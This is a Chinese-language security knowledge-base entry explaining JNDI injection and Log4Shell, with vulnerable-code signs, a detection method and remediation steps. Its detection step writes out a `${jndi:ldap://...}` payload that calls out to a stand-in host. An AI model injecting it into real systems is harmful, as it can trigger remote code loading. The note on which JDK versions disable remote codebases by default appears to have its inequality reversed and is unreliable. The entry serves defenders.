---
title: JNDI 注入（Log4Shell 类漏洞）
category: web-security
tags: [jndi, rce, log4j]
cve_id:
updated: 2026-09-06
---

# JNDI 注入原理

Java 应用将用户可控字符串交给 JNDI 查找（lookup）时，攻击者注入 `ldap://`/`rmi://` 地址诱导服务端加载远程恶意类实现 RCE。Log4j2 的 `${jndi:ldap://...}` 消息查找（Log4Shell，CVE-2021-44228）是其最著名形态，Spring/Elasticsearch 等组件均受波及。

## 漏洞代码特征

- `InitialContext.lookup(userInput)`、` JndiTemplate` 查找来源可外部控制。
- 引入 log4j-core < 2.15 且日志输出用户可控内容（UA、X-Forwarded-For）。
- 响应头/参数中可探测 `${jndi:ldap://dnslog}` 外带回连。

## 检测思路

1. 在日志可达输入点注入 `${jndi:ldap://dnslog.example/x}` 验证外带。
2. SCA 确认 log4j-core 版本与存在 lookup 汇点的组件。

## 修复建议

1. 升级 log4j-core ≥ 2.17.1；无法升级时移除 JndiLookup class 或设置 `log4j2.formatMsgNoLookups=true`。
2. 代码层禁止对不可信输入执行 JNDI 查找，白名单收窄可查名称。
3. 出口流量管控：应用服务器限制 LDAP/RMI 外联。
4. JDK 高版本（≤11.0.1 默认 com.sun.jndi.ldap.object.trustURLCodebase=false）可降低利用面，但不可作为唯一防线。
